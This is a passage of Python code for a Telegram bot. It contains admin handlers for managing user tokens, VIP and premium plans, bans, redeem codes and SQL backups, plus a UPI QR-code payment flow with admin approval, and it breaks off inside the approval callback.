    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Tokens to add:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_add_all_apply)

def admin_add_all_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        t = int((message.text or "").strip())
        if t <= 0:
            raise ValueError
        db = load_db()
        c = 0
        for uid in db["users"]:
            db["users"][uid]["tokens"] = db["users"][uid].get("tokens", 0) + t
            _add_history(db["users"][uid], "admin_add_all", t)
            c += 1
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ +{t} to {c} users!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_DEDUCT_ALL)
def admin_deduct_all(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Tokens to deduct:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_deduct_all_apply)

def admin_deduct_all_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        t = int((message.text or "").strip())
        if t <= 0:
            raise ValueError
        db = load_db()
        c = 0
        for uid in db["users"]:
            cur = db["users"][uid].get("tokens", 0)
            db["users"][uid]["tokens"] = max(0, cur - t)
            _add_history(db["users"][uid], "admin_deduct_all", -t)
            c += 1
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ -{t} from {c} users!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_ADD_ONE)
def admin_add_one(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Format: <code>UID TOKENS</code>\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_add_one_apply)

def admin_add_one_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        parts = (message.text or "").split()
        uid, t = parts[0], int(parts[1])
        if t <= 0:
            raise ValueError
        db = load_db()
        if uid not in db["users"]:
            raise KeyError
        db["users"][uid]["tokens"] = db["users"][uid].get("tokens", 0) + t
        _add_history(db["users"][uid], "admin_add", t)
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {uid} +{t}\n💰 {db['users'][uid]['tokens']}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except KeyError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except Exception:
        bot.send_message(message.chat.id, f"<blockquote>❌ Format: <code>UID TOKENS</code>\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_DEDUCT_ONE)
def admin_deduct_one(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Format: <code>UID TOKENS</code>\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_deduct_one_apply)

def admin_deduct_one_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        parts = (message.text or "").split()
        uid, t = parts[0], int(parts[1])
        if t <= 0:
            raise ValueError
        db = load_db()
        if uid not in db["users"]:
            raise KeyError
        cur = db["users"][uid].get("tokens", 0)
        db["users"][uid]["tokens"] = max(0, cur - t)
        _add_history(db["users"][uid], "admin_deduct", -t)
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {uid} -{t}\n💰 {db['users'][uid]['tokens']}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except KeyError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except Exception:
        bot.send_message(message.chat.id, f"<blockquote>❌ Format: <code>UID TOKENS</code>\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_CHECK_USER)
def admin_check_user(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>UID:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_check_apply)

def admin_check_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    uid = (message.text or "").strip()
    db = load_db()
    u = db["users"].get(uid)
    if not u:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    prem = u.get("premium_expiry") or "N/A"
    text = (f"<blockquote>👤 <b>User</b>\n{html.escape(str(u.get('name', 'N/A')))}\n{html.escape(str(u.get('username', 'N/A')))}\n"
            f"<code>{uid}</code>\n🪙 {u.get('tokens', 0)}\n📦 {u.get('plan', 'free')}\n"
            f"🔥 Premium Expiry: {prem}\n🚫 {u.get('banned')}\n"
            f"👥 Refs: {len(u.get('referrals', []))}\n{DEV_TAG}</blockquote>")
    bot.send_message(message.chat.id, text, reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_RESET_USER)
def admin_reset_user(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>UID:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_reset_apply)

def admin_reset_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    uid = (message.text or "").strip()
    db = load_db()
    if uid not in db["users"]:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    db["users"][uid].update({"tokens": 0, "plan": "free", "expiry": None, "premium_expiry": None, "banned": False})
    save_db(db)
    bot.send_message(message.chat.id, f"<blockquote>♻️ Reset: {uid}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_CODES_LIST)
def admin_codes_list(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    codes = db.get("redeem_codes", {})
    if not codes:
        bot.send_message(message.chat.id, f"<blockquote>No codes.\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    text = f"<blockquote>🎟 <b>Codes ({len(codes)})</b>\n"
    for code, d in list(codes.items())[:30]:
        if d.get("type") == "token":
            v = f"{d.get('value')} tokens"
        elif d.get("type") == "premium":
            v = f"Premium {d.get('days')}d"
        else:
            v = f"VIP {d.get('days')}d"
        text += f"<code>{code}</code> | {v} | {d.get('uses_left')}\n"
    text += f"{DEV_TAG}</blockquote>"
    bot.send_message(message.chat.id, text, reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_REVOKE_CODE)
def admin_revoke_code(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Code:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_revoke_apply)

def admin_revoke_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    code = (message.text or "").strip().upper()
    db = load_db()
    if code in db.get("redeem_codes", {}):
        del db["redeem_codes"][code]
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>🗑 Revoked: {code}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    else:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_STATS)
def admin_stats(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    users = db.get("users", {})
    total = len(users)
    vip = sum(1 for u in users.values() if u.get("plan") == "unlimited")
    tok = sum(1 for u in users.values() if u.get("tokens", 0) > 0)
    banned = sum(1 for u in users.values() if u.get("banned"))
    codes = len(db.get("redeem_codes", {}))
    tt = sum(u.get("tokens", 0) for u in users.values())
    now = datetime.now()
    prem = 0
    for u in users.values():
        if u.get("premium_expiry"):
            try:
                if datetime.strptime(u["premium_expiry"], "%Y-%m-%d %H:%M:%S") > now:
                    prem += 1
            except Exception:
                pass
    mode_str = "BASIC FREE" if db["settings"].get("free_mode", False) else "PAID"
    text = (f"<blockquote>📊 <b>Stats</b>\n👥 Users: {total}\n👑 VIP: {vip}\n"
            f"🔥 Premium: {prem}\n🪙 Token Holders: {tok}\n💎 Tokens: {tt}\n"
            f"⚡ Mode: {mode_str}\n🚫 Banned: {banned}\n🎟 Codes: {codes}\n{DEV_TAG}</blockquote>")
    bot.send_message(message.chat.id, text, reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_BAN)
def admin_ban(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>UID:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_ban_apply)

def admin_ban_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    uid = (message.text or "").strip()
    db = load_db()
    if uid not in db["users"]:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    db["users"][uid]["banned"] = True
    save_db(db)
    bot.send_message(message.chat.id, f"<blockquote>🚫 {uid} banned!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_UNBAN)
def admin_unban(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>UID:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_unban_apply)

def admin_unban_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    uid = (message.text or "").strip()
    db = load_db()
    if uid not in db["users"]:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    db["users"][uid]["banned"] = False
    save_db(db)
    bot.send_message(message.chat.id, f"<blockquote>✅ {uid} unbanned!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_SET_REF)
def admin_set_ref(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    cur = db["settings"].get("referral_credits", 1)
    msg = bot.send_message(message.chat.id, f"<blockquote>Ref credits (current: {cur}):\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_set_ref_apply)

def admin_set_ref_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        v = int((message.text or "").strip())
        if v < 0 or v > 100:
            raise ValueError
        db = load_db()
        db["settings"]["referral_credits"] = v
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {v} per invite\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ 0-100!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_MAINTENANCE)
def admin_maintenance(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    cur = db["settings"].get("maintenance", False)
    db["settings"]["maintenance"] = not cur
    save_db(db)
    status = "🔴 ON" if not cur else "🟢 OFF"
    bot.send_message(message.chat.id, f"<blockquote>🔧 Maintenance: {status}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_EXPORT_DB)
def admin_export_db(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        db = load_db()
        sql_lines = ["-- Neon PostgreSQL Backup Export", "BEGIN;"]
        for uid, u in db.get("users", {}).items():
            vals = [
                str(uid), str(u.get("tokens", 0)), str(u.get("premium_expiry") or ""),
                str(u.get("plan", "free")), str(u.get("expiry") or ""),
                str(u.get("username", "N/A")), str(u.get("name", "User")),
                json.dumps(u.get("history", []), ensure_ascii=False),
                str(u.get("referred_by") or ""),
                json.dumps(u.get("referrals", []), ensure_ascii=False),
                "1" if u.get("banned") else "0", str(u.get("joined", "N/A"))
            ]
            esc = ["'" + v.replace("'", "''") + "'" for v in vals]
            sql_lines.append(f"INSERT INTO users VALUES ({esc[0]}, {vals[1]}, {esc[2]}, {esc[3]}, {esc[4]}, {esc[5]}, {esc[6]}, {esc[7]}, {esc[8]}, {esc[9]}, {vals[10]}, {esc[11]}) ON CONFLICT (uid) DO NOTHING;")
        sql_lines.append("COMMIT;")
        bio = io.BytesIO("\n".join(sql_lines).encode("utf-8"))
        bio.name = "neon_database_backup.sql"
        bot.send_document(message.chat.id, bio, caption="📤 Neon PostgreSQL Backup (.sql)\n👑 Credit: @GOD_AYUSH")
    except Exception as e:
        bot.send_message(message.chat.id, f"<blockquote>❌ {html.escape(str(e))}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(commands=['setpremium', 'setvip_days'])
def cmd_set_premium_direct(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        parts = message.text.split()
        if len(parts) != 3:
            raise ValueError("Format galat hai")
        target_uid = parts[1].strip()
        days = int(parts[2].strip())
        if days <= 0:
            raise ValueError("Days 0 se bada hona chahiye")
        db = load_db()
        if target_uid not in db["users"]:
            bot.reply_to(message, f"<blockquote>❌ User ID <code>{target_uid}</code> database me nahi mili.\n{DEV_TAG}</blockquote>")
            return
        expiry_date = (datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d %H:%M:%S")
        db["users"][target_uid]["plan"] = "unlimited"
        db["users"][target_uid]["expiry"] = expiry_date
        db["users"][target_uid]["premium_expiry"] = expiry_date
        _add_history(db["users"][target_uid], f"admin_set_premium_{days}d", 0)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>Premium & VIP Set Successfully!</b>\n\n"
                              f"👤 User ID: <code>{target_uid}</code>\n"
                              f"📅 Days: <b>{days} Days</b>\n"
                              f"⏰ Expiry: {expiry_date}\n"
                              f"💎 Features: Premium Hacking Unlocked\n"
                              f"👑 Plan: VIP Unlimited\n{DEV_TAG}</blockquote>")
        try:
            bot.send_message(int(target_uid), f"<blockquote>🎉 <b>Congratulations!</b>\n\n"
                                              f"Admin ne aapko <b>{days} Days</b> ke liye Premium & VIP diya hai.\n"
                                              f"Ab aap saare premium features use kar sakte hain!\n{DEV_TAG}</blockquote>")
        except Exception:
            pass
    except ValueError:
        bot.reply_to(message, f"<blockquote>❌ <b>Invalid Format!</b>\n\n"
                              f"Format: <code>/setpremium User_ID Days</code>\n"
                              f"Example: <code>/setpremium 7758917200 30</code>\n{DEV_TAG}</blockquote>")
    except Exception as e:
        bot.reply_to(message, f"<blockquote>❌ Error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>")

@bot.message_handler(commands=['setvip'])
def cmd_setvip(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        _, u, d = message.text.split()
        d = int(d)
        db = load_db()
        if u not in db["users"]:
            bot.reply_to(message, f"❌ Not found\n👑 Credit: @GOD_AYUSH")
            return
        db["users"][u]["plan"] = "unlimited"
        db["users"][u]["expiry"] = (datetime.now() + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
        _add_history(db["users"][u], f"setvip_{d}d", 0)
        save_db(db)
        bot.reply_to(message, f"✅ {u} → {d}d VIP\n👑 Credit: @GOD_AYUSH")
    except Exception:
        bot.reply_to(message, f"❌ <code>/setvip UID DAYS</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['addtokens'])
def cmd_addtokens(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        _, u, t = message.text.split()
        t = int(t)
        db = load_db()
        if u not in db["users"]:
            bot.reply_to(message, f"❌ Not found\n👑 Credit: @GOD_AYUSH")
            return
        db["users"][u]["tokens"] = db["users"][u].get("tokens", 0) + t
        _add_history(db["users"][u], "addtokens", t)
        save_db(db)
        bot.reply_to(message, f"✅ {u} +{t}\n👑 Credit: @GOD_AYUSH")
    except Exception:
        bot.reply_to(message, f"❌ <code>/addtokens UID TOKENS</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['broadcast_vip'])
def cmd_broadcast_vip(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        _, d = message.text.split()
        d = int(d)
        db = load_db()
        exp = (datetime.now() + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
        c = 0
        for uid in db["users"]:
            db["users"][uid]["plan"] = "unlimited"
            db["users"][uid]["expiry"] = exp
            _add_history(db["users"][uid], f"broadcast_vip_{d}d", 0)
            c += 1
        save_db(db)
        bot.reply_to(message, f"🎉 {d}d VIP → {c} users\n👑 Credit: @GOD_AYUSH")
    except Exception:
        bot.reply_to(message, f"❌ <code>/broadcast_vip DAYS</code>\n👑 Credit: @GOD_AYUSH")

def money(value):
    return Decimal(str(value)).quantize(Decimal("0.01"), rounding=ROUND_HALF_UP)

def buy_keyboard():
    db = load_db()
    disc = db["settings"].get("discount_rate", 0)
    mk = types.InlineKeyboardMarkup(row_width=1)
    for pid, plan in db.get("plans", {}).items():
        if plan.get("active", True):
            orig = money(plan.get("price", 0))
            if disc > 0:
                final = money(orig * (Decimal("1") - Decimal(str(disc)) / Decimal("100")))
                label = f"🛍 {plan.get('name', pid)} | ₹{final} ({disc}% OFF)"
            else:
                label = f"🛍 {plan.get('name', pid)} | ₹{orig}"
            mk.add(types.InlineKeyboardButton(label, callback_data=f"buy_plan:{pid}"))
    return mk

@bot.message_handler(commands=['removepremium'])
def cmd_remove_premium(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            raise ValueError
        target_uid = parts[1].strip()
        db = load_db()
        if target_uid not in db["users"]:
            bot.reply_to(message, f"<blockquote>❌ User <code>{target_uid}</code> not found.\n{DEV_TAG}</blockquote>")
            return
        db["users"][target_uid]["premium_expiry"] = None
        _add_history(db["users"][target_uid], "admin_remove_premium", 0)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>Premium Removed!</b>\n👤 User: <code>{target_uid}</code>\n{DEV_TAG}</blockquote>")
        try:
            bot.send_message(int(target_uid), f"<blockquote>⚠️ Admin ne aapka Premium hata diya hai.\n{DEV_TAG}</blockquote>")
        except Exception:
            pass
    except Exception:
        bot.reply_to(message, f"❌ Format: <code>/removepremium UID</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['removevip'])
def cmd_remove_vip(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            raise ValueError
        target_uid = parts[1].strip()
        db = load_db()
        if target_uid not in db["users"]:
            bot.reply_to(message, f"<blockquote>❌ User <code>{target_uid}</code> not found.\n{DEV_TAG}</blockquote>")
            return
        db["users"][target_uid]["plan"] = "free"
        db["users"][target_uid]["expiry"] = None
        _add_history(db["users"][target_uid], "admin_remove_vip", 0)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>VIP Removed!</b>\n👤 User: <code>{target_uid}</code>\n{DEV_TAG}</blockquote>")
        try:
            bot.send_message(int(target_uid), f"<blockquote>⚠️ Admin ne aapka VIP hata diya hai.\n{DEV_TAG}</blockquote>")
        except Exception:
            pass
    except Exception:
        bot.reply_to(message, f"❌ Format: <code>/removevip UID</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['removetokens'])
def cmd_remove_tokens(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            raise ValueError
        target_uid = parts[1].strip()
        db = load_db()
        if target_uid not in db["users"]:
            bot.reply_to(message, f"<blockquote>❌ User <code>{target_uid}</code> not found.\n{DEV_TAG}</blockquote>")
            return
        db["users"][target_uid]["tokens"] = 0
        _add_history(db["users"][target_uid], "admin_remove_tokens", 0)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>Tokens Removed!</b>\n👤 User: <code>{target_uid}</code>\n💰 New Balance: 0\n{DEV_TAG}</blockquote>")
        try:
            bot.send_message(int(target_uid), f"<blockquote>⚠️ Admin ne aapke saare Tokens hata diye hain.\n{DEV_TAG}</blockquote>")
        except Exception:
            pass
    except Exception:
        bot.reply_to(message, f"❌ Format: <code>/removetokens UID</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['activeusers'])
def cmd_active_users(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    users = db.get("users", {})
    now = datetime.now()
    text = f"<blockquote>📊 <b>Active Users (Paid/Premium)</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    count = 0
    for uid, u in users.items():
        if int(uid) == ADMIN_ID:
            continue
        tokens = u.get("tokens", 0)
        is_vip = False
        vip_days_left = 0
        if u.get("plan") == "unlimited" and u.get("expiry"):
            try:
                exp = datetime.strptime(u["expiry"], "%Y-%m-%d %H:%M:%S")
                if exp > now:
                    is_vip = True
                    vip_days_left = (exp - now).days + 1
            except Exception:
                pass
        is_prem = False
        prem_days_left = 0
        if u.get("premium_expiry"):
            try:
                pexp = datetime.strptime(u["premium_expiry"], "%Y-%m-%d %H:%M:%S")
                if pexp > now:
                    is_prem = True
                    prem_days_left = (pexp - now).days + 1
            except Exception:
                pass
        if tokens > 0 or is_vip or is_prem:
            count += 1
            name = html.escape(str(u.get('name', 'N/A')))
            uname = html.escape(str(u.get('username', 'N/A')))
            text += f"👤 <b>{name}</b> | {uname}\n"
            text += f"🆔 <code>{uid}</code>\n"
            if is_vip:
                text += f"👑 VIP: {vip_days_left} days left\n"
            if is_prem:
                text += f"🔥 Premium: {prem_days_left} days left\n"
            if tokens > 0:
                text += f"🪙 Tokens: {tokens}\n"
            joined = u.get("joined", "N/A")
            text += f"📅 Joined: {joined}\n"
            text += "━━━━━━━━━━━━━━━━━━━━\n"
    if count == 0:
        bot.send_message(message.chat.id, f"<blockquote>📊 No active premium users found.\n{DEV_TAG}</blockquote>")
        return
    text += f"Total Active: <b>{count}</b>\n{DEV_TAG}</blockquote>"
    if len(text) > 4000:
        half = len(text) // 2
        split_idx = text.rfind('\n', 0, half)
        bot.send_message(message.chat.id, text[:split_idx])
        bot.send_message(message.chat.id, text[split_idx:])
    else:
        bot.send_message(message.chat.id, text)

@bot.message_handler(func=lambda m: m.text == BTN_BUY)
def direct_buy_menu(message):
    bot.send_message(message.chat.id, f"<blockquote>💳 <b>DIRECT BUY</b>\n{DEV_TAG}</blockquote>", reply_markup=buy_keyboard())

@bot.callback_query_handler(func=lambda c: c.data == "buy_open")
def buy_open_callback(call):
    if call.message.chat.type != "private":
        return
    bot.answer_callback_query(call.id)
    bot.send_message(call.message.chat.id, f"<blockquote>💳 Plans:\n{DEV_TAG}</blockquote>", reply_markup=buy_keyboard())

def _create_order_and_qr(call, pid):
    get_user_data(call.from_user)
    db = load_db()
    plan = db.get("plans", {}).get(pid)
    if not plan or not plan.get("active", True):
        bot.answer_callback_query(call.id, "Not available", show_alert=True)
        return
    orig = money(plan["price"])
    disc = db["settings"].get("discount_rate", 0)
    if disc > 0:
        dn = money(orig * Decimal(str(disc)) / Decimal("100"))
        amt = money(orig - dn)
    else:
        dn = money(0)
        amt = orig
    oid = uuid.uuid4().hex[:10].upper()
    uri = "upi://pay?" + urlencode({"pa": UPI_ID, "pn": "GOD_AYUSH", "am": f"{amt:.2f}", "cu": "INR", "tn": f"Order {oid}"})
    qr = qrcode.QRCode(box_size=8, border=3)
    qr.add_data(uri)
    qr.make(fit=True)
    img = qr.make_image(fill_color="black", back_color="white")
    bio = io.BytesIO()
    bio.name = "upi_qr.png"
    img.save(bio, format="PNG")
    bio.seek(0)
    db["pending_orders"][oid] = {
        "uid": str(call.from_user.id), "plan_id": pid, "plan": plan.copy(),
        "original": str(orig), "discount": str(dn), "amount": str(amt),
        "status": "awaiting_payment", "created": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    }
    save_db(db)
    cap = (f"<b>🧾 Order: <code>{oid}</code></b>\nPlan: {html.escape(str(plan.get('name', pid)))}\n"
           f"Original: ₹{orig}\n" + (f"Discount: -₹{dn}\n" if disc > 0 else "") +
           f"<b>Payable: ₹{amt}</b>\nUPI: <code>{html.escape(str(UPI_ID))}</code>\n\n"
           f"QR scan karke pay karein, phir screenshot bhejein.\n👑 Credit: @GOD_AYUSH")
    bot.answer_callback_query(call.id, "Order created")
    bot.send_photo(call.message.chat.id, bio, caption=cap, parse_mode="HTML")
    bot.send_message(call.message.chat.id, f"Order: <code>{oid}</code>\nAb payment screenshot bhejein.\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
    bot.register_next_step_handler_by_chat_id(call.message.chat.id, receive_payment_screenshot, oid)

@bot.callback_query_handler(func=lambda c: c.data == "buy_premium")
def buy_premium_callback(call):
    if call.message.chat.type != "private":
        return
    _create_order_and_qr(call, "prem")

@bot.callback_query_handler(func=lambda c: c.data.startswith("buy_plan:"))
def buy_plan_callback(call):
    if call.message.chat.type != "private":
        return
    pid = call.data.split(":", 1)[1]
    _create_order_and_qr(call, pid)

def receive_payment_screenshot(message, oid):
    db = load_db()
    order = db.get("pending_orders", {}).get(oid)
    if not order or order.get("uid") != str(message.from_user.id) or order.get("status") != "awaiting_payment":
        bot.send_message(message.chat.id, f"Invalid order.\n{DEV_TAG}")
        return
    if not message.photo:
        bot.send_message(message.chat.id, f"Screenshot as photo bhejein.\n{DEV_TAG}")
        bot.register_next_step_handler_by_chat_id(message.chat.id, receive_payment_screenshot, oid)
        return
    order["screenshot_file_id"] = message.photo[-1].file_id
    order["status"] = "pending_admin"
    save_db(db)
    mk = types.InlineKeyboardMarkup()
    mk.row(
        types.InlineKeyboardButton("✅ Approve", callback_data=f"pay_approve:{oid}"),
        types.InlineKeyboardButton("❌ Reject", callback_data=f"pay_reject:{oid}")
    )
    cap = (f"💳 <b>Payment</b>\nOrder: <code>{oid}</code>\nUser: <code>{order['uid']}</code>\n"
           f"Plan: {html.escape(str(order['plan'].get('name')))}\nAmount: ₹{order['amount']}\n👑 Credit: @GOD_AYUSH")
    bot.send_photo(ADMIN_ID, message.photo[-1].file_id, caption=cap, parse_mode="HTML", reply_markup=mk)
    bot.send_message(message.chat.id, f"📨 Sent to admin.\n{DEV_TAG}")

@bot.callback_query_handler(func=lambda c: c.data.startswith(("pay_approve:", "pay_reject:")))
def payment_review_callback(call):
    if not _is_admin(call.from_user.id):
        bot.answer_callback_query(call.id, "Admin only", show_alert=True)
        return
    action, oid = call.data.split(":", 1)
    db = load_db()
    order = db.get("pending_orders", {}).get(oid)
    if not order or order.get("status") != "pending_admin":
        bot.answer_callback_query(call.id, "Already processed", show_alert=True)
        return
    uid = order["uid"]
    if action == "pay_approve":
        u = db["users"].get(uid)
        if not u:
            bot.answer_callback_query(call.id, "User missing", show_alert=True)
            return
        plan = order["plan"]
        if plan.get("kind") == "tokens":
            a = int(plan.get("value", 0))
            u["tokens"] = int(u.get("tokens", 0)) + a
            _add_history(u, f"purchase_{oid}", a)
        elif plan.get("kind") == "vip":
            d = int(plan.get("value", 0))
            base = datetime.now()
            try:
                old = datetime.strptime(u.get("expiry"), "%Y-%m-%d %H:%M:%S")
                if u.get("plan") == "unlimited" and old > base:
                    base = old
            except Exception:
                pass
            u["plan"] = "unlimited"
            u["expiry"] = (base + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
            _add_history(u, f"purchase_vip_{oid}", 0)
        elif plan.get("kind") == "premium":
            d = int(plan.get("value", 0))
            base = datetime.now()
            try:
                old = datetime.strptime(u.get("premium_expiry"), "%Y-%m-%d %H:%M:%S")
                if old > base:
                    base = old
            except Exception:
                pass
            u["premium_expiry"] = (base + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
            _add_history(u, f"purchase_prem_{oid}", 0)
        order["status"] = "approved"
        save_db(db)
        bot.send_message(int(uid), f"✅ Payment verified. <b>{html.escape(str(plan.get('name')))}</b> activated. Order <code>{oid}</code>.\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
        bot.answer_callback_query(call.id, "Approved")
        try:
            bot.edit_message_caption((call.message.caption or "") + "\n✅ APPROVED", call.message.chat.id, call.message.message_id, parse_mode="HTML", reply_markup=None)
        except Exception:
            pass
